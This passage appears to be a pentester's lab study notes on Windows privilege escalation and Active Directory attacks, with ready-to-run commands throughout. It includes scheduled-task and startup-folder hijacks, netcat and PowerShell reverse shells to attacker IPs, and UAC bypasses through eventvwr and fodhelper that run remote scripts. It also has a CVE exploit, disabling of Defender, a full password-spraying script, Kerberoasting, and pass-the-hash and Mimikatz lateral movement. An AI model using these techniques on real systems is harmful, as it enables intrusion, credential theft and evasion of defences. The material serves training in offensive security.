Task to Run:       "C:\\ProgramData\\BackupSvc\\decoy-web.ps1"
Run as User:       SYSTEM
Schedule Type:     At system startup
```
The important details are that the task runs as SYSTEM and executes at system startup.

Examine the script
In PowerShell:
```
cat C:\ProgramData\BackupSvc\decoy-web.ps1
```
Inspect the file permissions
```
get-acl C:\ProgramData\BackupSvc\decoy-web.ps1 | fl
OR
icacls C:\ProgramData\BackupSvc\decoy-web.ps1
```
```
BUILTIN\Users:(M)
```
`M` means Modify. or `W` modify

Therefore, we can overwrite a PowerShell script that will later execute with SYSTEM privileges.

check current username
```
whoami
```
add ourself to administrators
```
echo 'net localgroup administrators <current username> /add' > C:\ProgramData\BackupSvc\decoy-web.ps1
```
Check : 
```
cat C:\\ProgramData\\BackupSvc\\decoy-web.ps1
```

restart pc
```
Restart-Computer
```

After restart , we can check if we get `pwned!` or not :
```
netexec smb iplist -u <username> -p <pass>
```

Now that `<username>` has local administrator access, we can inspect other user profiles.
Enumerate the complete profile tree.
```
tree /a /f C:\Users
```
The important profile is:
```
C:\Users\svc_backup
```

OR 

Now dump hash's


##### ==🔴Method 2 (Preferred) :==

first we enumerate : 
switch to powershell
```
powershell
```
run : 
```
Get-ScheduledTask | ft TaskName,TaskPath,State
```

from here we will "not" choose tasks with default path of `\Microsoft\Windows`
we will see for other vulnerable paths
for ex. 
```
vulntask                                             \              
```
now we enumerate more on the task we found 
```
schtasks /query /fo LIST /v /tn <TASK NAME>
```
from here look for path of task and other details : 
```
Next Run Time:                        N/A (n/A : we can run it whenever we want)
Task To Run:                          C:\tasks\schtask.bat 
Scheduled Task State:                 Enabled
Run As User:                          taskusr1
Schedule Type:                        At system start up
```

now we have to check if we have write permission on the task file location or not 
```
icacls C:\tasks\schtask.bat 
```
or
switch to PowerShell : 
```
powershell
```
run : 
```
Get-Acl -Path "C:\tasks\schtask.bat" | fl
```

if users have full access :
now in this scheduled task well add a new line for our reverse shell or use netcat
Start a listener on Kali and then append a line
```
>    # to replace the contents of the file
>>   # to append / add new lines in bottom
```

```
echo c:\tools\nc64.exe -e cmd.exe 192.168.163.199 4444 > C:\tasks\schtask.bat
or 
echo <path_for_reverse_shell> >> <path_for_script.ps1> 
```
check : 
```
type C:\tasks\schtask.bat
```
first well start our listener on kali 
```
rlwrap -f . nc -lvnp 4444
```

now if it says the scheduled task is made run on startup 
if we have the permission to restart/run the task we could do : 
```
schtasks /run /tn vulntask
```
or 
you can restart the windows vm if we have permission 
```
shutdown -r
```
we will get shell back

#### ==🔵Startup Apps==

from the winpeas the output 
```
grep -aiA 10 "startup" windows.txt
```
look for : 
```
    Folder: C:\ProgramData\Microsoft\Windows\Start Menu\Programs\Startup
    FolderPerms: Users [Allow: AllAccess]
```


we go to the startup folders common for all users : 
```
cd C:\ProgramData\Microsoft\Windows\Start Menu\Programs\Startup
```
we check our current permissions in this directory 
```
icacls .
```
we only look for  W (Write-only access)* , M (Modify access), F (Full access) for our group
so it means we can edit this path 


now we make a reverse shell and transfer it there
```
msfvenom -p windows/x64/shell_reverse_tcp LHOST=192.168.163.199 LPORT=4444 -f exe -o reverse.exe
```
Start listener on Kali:
```bash
rlwrap -f . nc -lvnp 4444
```
start python server : 
```
python3 -m http.server 8000
```
Transfer to target:
```cmd
certutil -f -urlcache http://192.168.163.199:8000/reverse.exe "C:\ProgramData\Microsoft\Windows\Start Menu\Programs\StartUp\reverse.exe"
```


now if lab says simulate admin login 
from winpeas output : 
```
grep -aiA 10 "putty" windows.txt
```
if we got amin user and pass for putty 
so well use rdp or ssh to login 
```
xfreerdp /v:10.49.133.136 /u:admin /p:password123 /cert:ignore /dynamic-resolution
ssh admin@<target-ip>
```

now on the current user terminal which we already have enter any command ex. `whoami`
```
C:\Users\user>whoami
```
we get admin shell back on our listener
#### ==🔵Insecure GUI Apps==

==🔵Paint : ==

there is a "admin paint" shortcut on the desktop 
so we can tell by the name it is opening with admin privileges

run it 
when we click it it opened cmd for a second then paint app opens 

now we check from which user this process is running : 
```
tasklist /v | findstr /i paint
```

we can see it is running with user : "admin"

now go to the opened paint application 
In Paint, click "File" and then "Open". 

In the open file dialog box, click in the navigation input and paste
type the full path shown on top of file system 
```
C:\Windows\System32\cmd.exe
```
Press Enter to spawn a command prompt running with admin privileges.


==🔵File Explorer : ==

open file explorer 

first go to File > Open Windows PowerShell > frequent places : desktop
then again come back and repeat : 
you will get option to "open windows PowerShell as administrator"

#### ==🔵Windows UAC Bypass ( If Already Admin : Medium to High Integrity)==

if `whoami /all` shows :
```
Enabled group
BUILTIN\Administrators

Mandatory Label\Medium Mandatory Level Label
```
##### About : 

Admin Medium to High Integrity privilege escalation : 
Conditions : 
1. UAC is enabled
2. User is already in administrators group
3. Shell is already of medium integrity

Check UAC enabled
```
0 – Disabled (never notify)
2 – Always notify (anything that requires admin)
3 - Notify when apps make changes, not me (desktop is not
dimmed)
5 – Default (notify when apps make changes, not me)
```

now we have to check if UAC is enabled or not 
```
reg query HKEY_LOCAL_MACHINE\Software\Microsoft\Windows\CurrentVersion\Policies\System\ /v ConsentPromptBehaviorAdmin
```
we can see its value is 5 i.e (0x5)
##### ==🔵Method 1 : eventvwr.exe==

Check if auto elevate is linked to this particular executable:
```
powershell -C Get-Content -Path C:\Windows\System32\eventvwr.exe | findstr /i "autoElevate"
```
press enter , it should return : `<autoElevate>true</autoElevate>`
If yes , next : 

Next, switch to cmd.exe for these registry settings :
```
REG ADD HKEY_CURRENT_USER\Software\Classes\mscfile\shell\open\command

REG ADD HKEY_CURRENT_USER\Software\Classes\mscfile\shell\open\command /v DelegateExecute /t REG_SZ
```

place `netcat` in this folder first (or of your choice and then change location in next command also) : 
```
c:\windows\tasks\nc.exe
```

CHANGE KALI IP HERE :
```
REG ADD HKEY_CURRENT_USER\Software\Classes\mscfile\shell\open\command /d "c:\windows\tasks\nc.exe -nv 192.168.142.71 445 -e cmd.exe" /f
```

now back on kali :
```
rlwrap nc -lnvp 445
```

in windows , run :
```
eventvwr
```

NOTE : IF `nc.exe` doesn't work then try `nc64.exe`

----

```
Set-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "(default)" -Value "C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -ep bypass C:\users\robert\downloads\work2\obfuscated.ps1" -Force
```

##### ==🔵Method 2 : fodhelper.exe==

first check if the binary even exists
Check if auto elevate is linked to this particular executable:
```
powershell -C Get-Content -Path C:\Windows\System32\fodhelper.exe | findstr /i "autoElevate"
```
IF THIS COMMAND SHOWS ERROR , THEN THIS BINARY IS NOT PRESENT , SWITCH TO ANOTHER METHOD

Next, switch to cmd.exe for these registry settings
Now we set some registry keys to abuse this weaknesses and use it's autoelevate and it's high integrity level to escalate our privileges:

CHANGE KALI IP HERE IN SECOND COMMAND
```
set REG_KEY=HKCU\Software\Classes\ms-settings\Shell\Open\command

set CMD="C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -nop -ep bypass -WindowStyle Hidden IEX (iwr -usebasicparsing https://8bgmcm-ip-192-42-116-216.tunnelmole.net/test.ps1)"

reg add %REG_KEY% /v "DelegateExecute" /d "" /f

reg add %REG_KEY% /d %CMD% /f
```

Time to start a listener and get high privileged integrity level:
on kali : 
```
rlwrap nc -lnvp 443
```
on windows , run :
```
fodhelper.exe
```

----

Clearing our tracks:
```
reg delete HKCU\Software\Classes\ms-settings\ /f
```

Works in PowerShell memory
```
New-Item "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Force

New-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "DelegateExecute" -Value "" -Force

Set-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "(default)" -Value "C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -ep bypass C:\users\ryan\desktop\ninja22.ps1" -Force

Start-Process "C:\Windows\System32\fodhelper.exe" -WindowStyle Hidden

Turn off AV
Set-MpPreference -DisableRealtimeMonitoring $true
```

----

```
Set-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "(default)" -Value "C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -nop -ep bypass -WindowStyle Hidden IEX (iwr -usebasicparsing https://8bgmcm-ip-192-42-116-216.tunnelmole.net/test.ps1)" -Force
```

##### ==🔵Method 3 : fodhelper (NO GUI required , ONLY CMD REQUIRED)==

we start another reverse shell listener in another terminal 
so we get a shell from our initial rev shell 
```
rlwrap -f . nc -lvnp 4444
```

we save the reg key in environment variable so we don't have to set it again and again 
```
set REG_KEY="HKCU\Software\Classes\ms-settings\Shell\Open\command"
```

DOWNLOAD NETCAT TO THAT WINDOWS MACHINE FIRST
```
certutil -f -urlcache http://192.168.142.71:8000/nc64.exe "nc64.exe"
```

set variable as well 
```
set CMD="C:\Users\public\nc64.exe -e cmd.exe 192.168.142.71 4444"
```

now we need to reference environment variable 
% sign is for referencing
inside the REG_KEY environment variable we set we are adding a sub key 
```
reg add %REG_KEY% /v "DelegateExecute" /d "" /f
```

we gave reverse shell command in CMD so we put it here
```
reg add %REG_KEY% /d %CMD% /f
```

so what we did till now 
1. in fodhelper , there is a registry key , in which it is told which command is to be run for this setting/ this particular action 
2. so that setting has a key "HKCU\Software\Classes\ms-settings\Shell\Open\command"
3. this key tells which command we have to open inside the windows settings 
4. additional paramets also go with this command
5. so we updated the original command and uplaoded our malicious command
6. we do "DelegateExecute" so it runs with all the users

now we will run 
```
fodhelper.exe
```
and it will go to its regisrty key "HKCU\Software\Classes\ms-settings\Shell\Open\command" and check which setting page to open its setting page 
which has our malicious command

in our additional listener , 
we get rev shell back with high integrity level
##### Method 4 : msconfig (GUI ACCESS REQUIRED) :

from apps search `msconfig` and open `system configuration`
go to
tools > command prompt > launch 
a cmd will open with admin and high integrity level 

##### Method 5 : Authorization Manager (azman) (GUI ACCESS REQUIRED)

press : windows + R or search for `run` in apps
type : 
```
azman.msc
```

go to help > help topics 
right click in middle 
go to view source 

notepad will open 
now click 
file > open 

In the open file dialog box, click in the navigation input and paste: 
type the full path shown on top of file system 
```
C:\Windows\System32\cmd.exe
```
press enter 
it will open a admin cmd with high integrity level 

#### ==🔵Vulnerable Software==

enumerate what all software's is installed : 
```
wmic product get name,version,vendor
```
then we will search for exploits of those versions on searchsploit/explpotDB or GitHub or other websites

dont look for normal softwares like aws , amazon , visual c++
look for 3rd party ex . "VNC Server 6.8.0" ; "Druva inSync 6.6.3"

sample 2 methods for ==🔵Druva inSync 6.6.3== : 
###### ==🔵Method 1 - Add yourself to Administrators group :==

exploit : https://github.com/yevh/CVE-2020-5752-Druva-inSync-Windows-Client-6.6.3---Local-Privilege-Escalation-PowerShell-/blob/main/DruvaPE.ps1
we download the script : DruvaPE.ps1 

we edit the file 
```
gedit DruvaPE.ps1 
```
in the $cmd= value 
we enter what we want it to execute 

so we replace : 
```
$cmd = "powershell IEX(New-Object Net.Webclient).downloadString('http://192.168.163.199:8080/shell.ps1')"
```
with : 
```
$cmd = "net localgroup Administrators thm-unpriv /add"
```
we add our current user name "thm-unpriv" in the administrators group
also , we comment out the last line because we don't want it to be executed

save and exit
start python server on kali : 
```
python3 -m http.server 8000
```
download the main exploit on windows 
```cmd
certutil -f -urlcache http://192.168.163.199:8000/DruvaPE.ps1 DruvaPE.ps1
```
Start listener on Kali:
```bash
rlwrap -f . nc -lvnp 4444
```
now open powershell
```
powershell
```
import in powershell
```
Import-Module .\DruvaPE.ps1
```
so we got added to administrators group now 
we are administrators now 

###### ==🔵Method 2 - Reverse shell : ==

we replace the value with our "powershell reverse shell"
https://gist.github.com/egre55/c058744a4240af6515eb32b2d33fbed3

Exploit Script : 
replace the kali ip here 
Use single quotes for the outer PowerShell string and keep the inner command in double quotes:
```
$cmd = 'powershell -c "IEX(New-Object System.Net.WebClient).DownloadString(''http://192.168.163.199:8000/mypowershell.ps1'')"'
```

with your reverse shell looking like:
Payload script : 
replace the kali ip here 
```
$client = New-Object System.Net.Sockets.TCPClient("192.168.163.199",4444);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + "PS " + (pwd).Path + "> ";$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()
```
you should get a shell on your Netcat listener on port 4444

so we now edit the exploit : 
```
gedit DruvaPE.ps1
```
paste the PowerShell reverse shell in the required place 
also , we comment out the last line because we don't want it to be executed

now we make the payload which it will take up from our kali 
```
gedit mypowershell.ps1
```
and paste reverse shell there and save and exit

now we transfer exploit it to windows 
start python server on kali : 
```
python3 -m http.server 8000
```
download the main exploit on windows 
```cmd
certutil -f -urlcache http://192.168.163.199:8000/DruvaPE.ps1 DruvaPE.ps1
```
Start listener on Kali:
```bash
rlwrap -f . nc -lvnp 4444
```
now open powershell
```
powershell
```
import in powershell
```
Import-Module .\DruvaPE.ps1
```
we get a reverse shel back as nt authority\system 

#### ==🔵Bypassing Applocker :==

If you logged in with RDP and a pop-up appears :
```
This app has been blocked by your system
administrator.
Contact your system administrator for more info.
```

AppLocker is an application whitelisting technology introduced with Windows 7. It allows restricting which programs users can execute based on the programs path, publisher, and hash.

You will have noticed that with the deployed machine, you cannot execute your binaries, and certain functions on the system will be restricted.

If AppLocker is configured with default AppLocker rules, we can bypass it by placing our executable in the following directory: 
```
C:\Windows\System32\spool\drivers\color
```
This is whitelisted by default.


# ==🟣Active Directory==

#### ==🟢Methodology : ==



### ==🟢Authentication : ==

##### ==🔵Responder - LLMNR/NBT-NS/mDNS Poisoner and Rogue Authentication Servers==

to run : 
```
sudo python3 /usr/share/responder/Responder.py -I eth0 -v
```
copy the full hash and store in a file 
then we crack the hash 
For Password Hashes from SAM and SYSTEM files : 
```
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt --format=nt
```
Format : `RID : LM hash : NT hash`

----
##### ==🔵To dump all the service ticket : ==

```
python /usr/share/doc/python3-impacket/examples/GetUserSPNs.py <domain name>.local/<user username>:<user password> -dc-ip <domain controller ip> -request 
```
well get the tickets dump and their hashes in it

now we copy the complete hash from here and paste in a file and then crack the hash 

For common Kerberoasting hashes (`$krb5tgs$...`), John the Ripper can use:
```
john --format=krb5tgs hash.txt --wordlist=/usr/share/wordlists/rockyou.txt
```
Then show the recovered password:
```
john --show --format=krb5tgs hash.txt
```

### ==🟢Breaching :==

##### ==🔵NTLM and NetNTLM Authenticated Services :== 

If you already have some credentials : 
Password Spraying/brute force : 

make a list of usernames and 
We can run the script using the following command:
```
python ntlm_passwordspray.py -u <userfile> -f <fqdn> -p <password> -a <attackurl>
# python3 ntlm_passwordspray.py -u usernames.txt -f za.tryhackme.com -p 
```

```
- <userfile> - Textfile containing our usernames - _"usernames.txt"_
- <fqdn> - Fully qualified domain name associated with the organisation that we are attacking - _"za.tryhackme.com"_
- <password> - The password we want to use for our spraying attack - _"Changeme123"_
- <attackurl> - The URL of the application that supports Windows Authentication - _"http://ntlmauth.za.tryhackme.com"_
```

for errors : 
```
sudo python3 -m pip install requests-ntlm --break-system-packages
```
###### script : 

```python
#!/usr/bin/python3

import requests
from requests_ntlm import HttpNtlmAuth
import sys, getopt

class NTLMSprayer:
    def __init__(self, fqdn):
        self.HTTP_AUTH_FAILED_CODE = 401
        self.HTTP_AUTH_SUCCEED_CODE = 200
        self.verbose = True
        self.fqdn = fqdn

    def load_users(self, userfile):
        self.users = []
        lines = open(userfile, 'r').readlines()
        for line in lines:
            self.users.append(line.replace("\r", "").replace("\n", ""))

    def password_spray(self, password, url):
        print ("[*] Starting passwords spray attack using the following password: " + password)
        count = 0
        for user in self.users:
            response = requests.get(url, auth=HttpNtlmAuth(self.fqdn + "\\" + user, password))
            if (response.status_code == self.HTTP_AUTH_SUCCEED_CODE):
                print ("[+] Valid credential pair found! Username: " + user + " Password: " + password)
                count += 1
                continue
            if (self.verbose):
                if (response.status_code == self.HTTP_AUTH_FAILED_CODE):
                    print ("[-] Failed login with Username: " + user)
        print ("[*] Password spray attack completed, " + str(count) + " valid credential pairs found")

def main(argv):
    userfile = ''
    fqdn = ''
    password = ''
    attackurl = ''

    try:
        opts, args = getopt.getopt(argv, "hu:f:p:a:", ["userfile=", "fqdn=", "password=", "attackurl="])
    except getopt.GetoptError:
        print ("ntlm_passwordspray.py -u <userfile> -f <fqdn> -p <password> -a <attackurl>")
        sys.exit(2)

    for opt, arg in opts:
        if opt == '-h':
            print ("ntlm_passwordspray.py -u <userfile> -f <fqdn> -p <password> -a <attackurl>")
            sys.exit()
        elif opt in ("-u", "--userfile"):
            userfile = str(arg)
        elif opt in ("-f", "--fqdn"):
            fqdn = str(arg)
        elif opt in ("-p", "--password"):
            password = str(arg)
        elif opt in ("-a", "--attackurl"):
            attackurl = str(arg)

    if (len(userfile) > 0 and len(fqdn) > 0 and len(password) > 0 and len(attackurl) > 0):
        #Start attack
        sprayer = NTLMSprayer(fqdn)
        sprayer.load_users(userfile)
        sprayer.password_spray(password, attackurl)
        sys.exit()
    else:
        print ("ntlm_passwordspray.py -u <userfile> -f <fqdn> -p <password> -a <attackurl>")
        sys.exit(2)



if __name__ == "__main__":
    main(sys.argv[1:])
```

##### ==🔵Enumerating Config Files :== 

McAfee embeds the credentials used during installation : 

```
scp thm@THMJMP1.za.tryhackme.com:C:/ProgramData/McAfee/Agent/DB/ma.db .
```

open the database : 
```
sqlitebrowser ma.db
```

Using sqlitebrowser, we will select the Browse Data option and focus on the AGENT_REPOSITORIES table
We are particularly interested in the second entry focusing on the DOMAIN, AUTH_USER, and AUTH_PASSWD field entries

https://github.com/funoverip/mcafee-sitelist-pwd-decryption

```
python3 mcafee_sitelist_pwd_decrypt.py <AUTH PASSWD VALUE>
```

### ==🟢Enumeration : ==

#### ==🔵Runas (login to network)==
```
runas.exe /netonly /user:<domain>\<username> cmd.exe
```
#### ==🔵Enumerate contents of SYSVOL since there may be some additional AD credentials lurking there.==
```
dir \\za.tryhackme.com\SYSVOL\
```

#### ==🔵Task manager : ==
1. go to task manager 
2. click on more details 
3. click on users
here will find which all additional users are logged into this machine 

#### ==🔵Microsoft Management Console (GUI/RDP  access required)==

steps to install the Snap-Ins: (skip this step if mmc opens directly in the next step)
1. Press **Start**
2. Search **"Apps & Features"** and press enter
3. Click **Manage Optional Features**
4. Click **Add a feature**
5. Search for **"RSAT"**
6. Select "**RSAT: Active Directory Domain Services and Lightweight Directory Tools"** and click **Install**

now You can start MMC by using the Windows Start/search button, searching run, and typing in MMC
now to enumerate AD we need to add snap-ins
In MMC, we can now attach the AD RSAT Snap-In:
1. Click **File** -> **Add/Remove Snap-in**
2. Select and **Add** all three Active Directory Snap-ins
3. Click ok / through any errors and warnings  
4. Right-click on **Active Directory Domains and Trusts** and select **Change Forest**
5. Enter _za.tryhackme.com_ as the **Root domain** and Click **OK**
6. Right-click on **Active Directory Sites and Services** and select **Change Forest**
7. Enter _za.tryhackme.com_ as the **Root domain** and Click OK
8. Right-click on **Active Directory Users and Computers** and select **Change Domain**
9. Enter _za.tryhackme.com_ as the **Domain** and Click **OK**
10. Right-click on **Active Directory Users and Computers** in the left-hand pane  
11. Click on **View** -> **Advanced Features**

Expand active directory users and computers
then expand the domain name

expand the People directory

Clicking on any of these users will allow us to review all of their properties and attributes. We can also see what groups they are a member of:

We can also use MMC to find hosts in the environment. If we click on either Servers or Workstations, the list of domain-joined machines will be displayed.

If we had the relevant permissions, we could also use MMC to directly make changes to AD, such as changing the user's password or adding an account to a specific group.

#### ==🔵Command Prompt==

###### Users

list all users in the AD domain
```
net user /domain
```

enumerate more detailed information about a single user account:
```
net user <username> /domain
```

###### Groups

enumerate the groups of the domain
```
net group /domain
```

enumerate more details such as membership(users in a group) to a group : 
```
net group "group name" /domain
```

###### Password Policy

enumerate the password policy of the domain : 
```
net accounts /domain
```

###### Benefits & Drawbacks : 
- No additional or external tooling is required, and these simple commands are often not monitored for by the Blue team.
- We do not need a GUI to do this enumeration.
- VBScript and other macro languages that are often used for phishing payloads support these commands natively so they can be used to enumerate initial information regarding the AD domain before more specific payloads are crafted.

Drawbacks : 
- The `net` commands must be executed from a domain-joined machine. If the machine is not domain-joined, it will default to the WORKGROUP domain.
- The `net` commands may not show all information. For example, if a user is a member of more than ten groups, not all of these groups will be shown in the output.

#### ==🔵PowerShell==

switch to power shell first
```
powershell
```
###### Users

 enumerate AD users:
 ```
 Get-ADUser -Identity <account name> -Server za.tryhackme.com -Properties *
 ```

we can also use the `-Filter` parameter that allows more control over enumeration and use the `Format-Table` cmdlet to display the results neatly:
```
Get-ADUser -Filter 'Name -like "*stevens"' -Server za.tryhackme.com | Format-Table Name,SamAccountName -A
```
###### Groups

enumerate AD groups: 
```
Get-ADGroup -Identity Administrators -Server za.tryhackme.com -Properties *
```

enumerate group membership : 
```
Get-ADGroupMember -Identity Administrators -Server za.tryhackme.com
```
###### AD Objects

all AD objects that were changed after a specific date: 
```
$ChangeDate = New-Object DateTime(2022, 02, 28, 12, 00, 00)
# make date to our format first
```

```
Get-ADObject -Filter 'whenChanged -gt $ChangeDate' -includeDeletedObjects -Server za.tryhackme.com
```

If we wanted to perform a password spraying attack without locking out accounts (account which lockout after few attempts)
we can use this to enumerate accounts that have a badPwdCount that is greater than 0, to avoid these accounts in our attack:
so we exclude these accounts
```
Get-ADObject -Filter 'badPwdCount -gt 0' -Server za.tryhackme.com
```

###### Domains

retrieve additional information about the specific domain:
```
Get-ADDomain -Server za.tryhackme.com
```
info about : container used to store deleted AD objects

###### Altering AD Objects

force changing the password of our AD user : 
```
Set-ADAccountPassword -Identity gordon.stevens -Server za.tryhackme.com -OldPassword (ConvertTo-SecureString -AsPlaintext "old" -force) -NewPassword (ConvertTo-SecureString -AsPlainText "new" -Force)
```
Remember to change the identity value and password for the account you were provided with for enumeration

#### ==🔵Bloodhound==

###### Setup : 

sharp hound is data collector ; should be on widows machine
bloodhound is data visualizer ; should be on attacker machine

Download bloodhound from : Source code (zip) : https://github.com/SpecterOps/BloodHound/releases
Download Sharphound from : SharpHound_v2.17.0_windows_x86.zip : https://github.com/SpecterOps/SharpHound/releases
###### Sharp hound install and run : 

transfer sharphound to windows : 
```
python3 -m http.server 8000
certutil -f -urlcache http://10.150.71.44:8000/SharpHound.exe SharpHound.exe
```
run sharphound 
```
SharpHound.exe --CollectionMethods all --Domain za.tryhackme.com --ExcludeDCs
```

now transfer the results from sharphound back to linux using smb with authentication : 
On Kali Create a folder:
```
mkdir -p ~/bloodhound-share
```
Start the SMB server:
```
sudo impacket-smbserver share ~/bloodhound-share -smb2support -username labuser -password LabPassword123
```
Leave that terminal running.
On the Windows AD machine
Connect to it:
```
net use \\10.150.71.44\share /user:labuser LabPassword123
```
Then copy:
```
copy 20261008121652_BloodHound.zip \\10.150.71.44\share\
```
###### blood hound install and run : 

Install BloodHound

On Kali:
```
sudo apt update
sudo apt install -y bloodhound
```
Then run the setup:
```
sudo bloodhound-setup
```
Follow the prompts. It will set up the required database components.
###### Start BloodHound

```
sudo bloodhound-setup
```

```
sudo bloodhound-start
```
Then launch:
```
bloodhound
```
###### If error : 

if `PostgreSQL collation mismatch` error : 
run:
```
sudo -u postgres psql -d postgres
```
At the PostgreSQL prompt:
```
ALTER DATABASE template1 REFRESH COLLATION VERSION;
ALTER DATABASE postgres REFRESH COLLATION VERSION;
\q
```
Then rerun:
```
sudo bloodhound-setup
```

###### Neo4j login : 

You'll see the Neo4j login.
Use:
```
Username: neo4j
Password: neo4j
```
Neo4j will then force you to choose a **new password**.

Choose one and remember it.
ex. 
```
neo5j
```
###### Update BloodHound's Neo4j password

Open it:
```
sudo nano /etc/bhapi/bhapi.json
```

Change only the Neo4j `"secret"` value to the **new password you created in the Neo4j browser**.
with the **new password you just created**.
Save:
```
Ctrl + O
Enter
Ctrl + X
```
###### Start BloodHound

```
sudo bloodhound-start
```
If the launcher doesn't automatically open the interface, check:
```
bloodhound
bloodhound --no-sandbox
```

Log in with the default BloodHound account
```
Email Address: admin
Password: admin
```

Then import your SharpHound ZIP
You already have:
```
20261008121652_BloodHound.zip
```

### ==🟢Lateral Movement and Pivoting : ==

#### ==🔵Remotely Creating Services Using sc==

##### Step 1 : create a reverse shell

back on kali create a service binary 
```
msfvenom -p windows/x64/shell_reverse_tcp -f exe-service LHOST=10.150.74.24 LPORT=4444 -o testservice.exe
```
now start listener on kali 
```
rlwrap -cAr nc -lvnp 4444
```

##### Step 2 : login to initial user which we have credentials of

Assumed breach scenario , we have got credentials of a normal user
ex. 
```
user : damien.horton@thmjmp2.za.tryhackme.com
password : pABqHYKsG8L7
```
connect to the user via SSH:
```
ssh za\\damien.horton@thmjmp2.za.tryhackme.com
```

##### Step 3 : Upload our reverse shell to the another user who has administrative access :

We will use `t1_leonard.summers` credentials to upload our payload to the ADMIN$ share of THMIIS using smbclient from our kali:
```
smbclient -c 'put testservice.exe' -U t1_leonard.summers -W ZA '//thmiis.za.tryhackme.com/admin$/' <password>
```

`ADMIN$` = `C:Windows\`
##### Step 4 :  spawn a new shell with the other user's access token : 

so that we can execute the reverse shell uploaded there

upload net cat to the other user
```
smbclient -c 'put nc64.exe' -U t1_leonard.summers -W ZA '//thmiis.za.tryhackme.com/admin$/' <2nd user password>
```

first start second listener on kali (with a different port than we did for our reverse shell)
```
rlwrap -cAr nc -lvnp 4443
```

from the first user shell , execute :
```
runas /netonly /user:ZA.TRYHACKME.COM\t1_leonard.summers "c:\tools\nc64.exe -e cmd.exe ATTACKER_IP 4443"
```
it will ask for password , enter it of the second user

We can receive the reverse shell connection using nc in our kali with the shell of second user
it wont show the name though when `whoami` is used
##### Step 5  : create a service on the 2nd user which will execute our reverse shell

on the new 2nd user shell : 
change the reverse shell name which you uploaded
```
sc.exe \\thmiis.za.tryhackme.com create THMservice-11112 binPath= "%windir%\testservice2.exe" start= auto
```

now we start the service 
```
sc.exe \\thmiis.za.tryhackme.com start THMservice-11112
```
we get a reverse shell back 

#### ==🔵(imp)PsExec - Pass the Hash (create service)==

from the password you got of the other user , make the nt hash of it

create python script for it 
```
nano nthash.py
```
paste : 
```
from impacket.ntlm import compute_nthash

password = input("Password: ")
print(compute_nthash(password).hex())
```
save and exit 
run : 
```
python3 nthash.py
```
Enter the password when prompted.

```
impacket-psexec ZA/t1_leonard.summers@thmiis.za.tryhackme.com -hashes :<generated hash>
```
we get reverse shell
#### ==🔵Moving Laterally Using WMI

##### Step 1 : create a reverse shell

back on kali create a service binary 
```
msfvenom -p windows/x64/shell_reverse_tcp -f msi LHOST=10.150.74.24 LPORT=4444 -o myinstaller.msi
```
now start listener on kali 
```
rlwrap -cAr nc -lvnp 4444
```

##### Step 2 : login to initial user which we have credentials of

Assumed breach scenario , we have got credentials of a normal user
ex. 
```
user : damien.horton@thmjmp2.za.tryhackme.com
password : pABqHYKsG8L7
```
connect to the user via SSH:
```
ssh za\\damien.horton@thmjmp2.za.tryhackme.com
```
##### Step 3 : Upload our reverse shell to the another user who has administrative access :

We will use `t1_corine.waters` credentials to upload our payload to the ADMIN$ share of THMIIS using smbclient from our kali:
```
smbclient -c 'put myinstaller.msi' -U t1_corine.waters -W ZA '//thmiis.za.tryhackme.com/admin$/' <password of 2nd user>
```

`ADMIN$` = `C:Windows\
##### Step 4 :  spawn a new shell with the other user's access token : 

so that we can execute the reverse shell uploaded there

upload net cat to the other user
```
smbclient -c 'put nc64.exe' -U t1_corine.waters -W ZA '//thmiis.za.tryhackme.com/admin$/' <2nd user password>
```

first start second listener on kali (with a different port than we did for our reverse shell)
```
rlwrap -cAr nc -lvnp 4443
```

from the first user shell , execute :
```
runas /netonly /user:ZA.TRYHACKME.COM\t1_corine.waters "c:\tools\nc64.exe -e cmd.exe 10.150.74.24 4443"
```
it will ask for password , enter it of the second user i.e `Korine.1994`

We can receive the reverse shell connection using nc in our kali with the shell of second user
it wont show the name though when `whoami` is used

##### Step 5  : create the WMI session and install the MSI : 

on the new 2nd user shell , start PowerShell:
```
powershell.exe
```

enter these commands 1 by 1 : 
```shell-session
$username = 't1_corine.waters';

$password = 'Korine.1994';

$securePassword = ConvertTo-SecureString $password -AsPlainText -Force;

$credential = New-Object System.Management.Automation.PSCredential $username, $securePassword;

$Opt = New-CimSessionOption -Protocol DCOM

$Session = New-Cimsession -ComputerName thmiis.za.tryhackme.com -Credential $credential -SessionOption $Opt -ErrorAction Stop

Invoke-CimMethod -CimSession $Session -ClassName Win32_Product -MethodName Install -Arguments @{PackageLocation = "C:\Windows\myinstaller.msi"; Options = ""; AllUsers = $false}

#change the <reverseshell.msi> name here if different
```
we get our reverse shell back 

#### ==🔵(imp)Mimikatz - Pass the Hash(dump hash from memory)==

ssh into the intial user : 
```
ssh za\\t2_felicia.dean@thmjmp2.za.tryhackme.com
```
User: ZA.TRYHACKME.COM\t2_felicia.dean
Password: iLov3THM!
we have admin access on this account 

start mimikatz
```
.\mimikatz.exe 
```
using this we can take out credentials , tickets from memory ; insert tickets into memory
we can also dump credentials from SAM and LSASS

enable the Windows debug privilege
```
mimikatz # privilege::debug
```

now to dump the logged in password : 
```
mimikatz # sekurlsa::logonPasswords
```
we get the NTLM hash from this for our required user

start listener : 
```
rlwrap -cAr nc -lvnp 5555
```

now on the 1st user shell : 
update username , attacker ip , ntlm hash ; check port
upload net cat there if not present
```shell-session
mimikatz # sekurlsa::pth /user:<username> /domain:za.tryhackme.com /ntlm:<ntlm hash> /run:"c:\tools\nc64.exe -e cmd.exe ATTACKER_IP 5555"
```

we get a reverse shell back
now we run : 
update the computer name you want access of
```shell-session
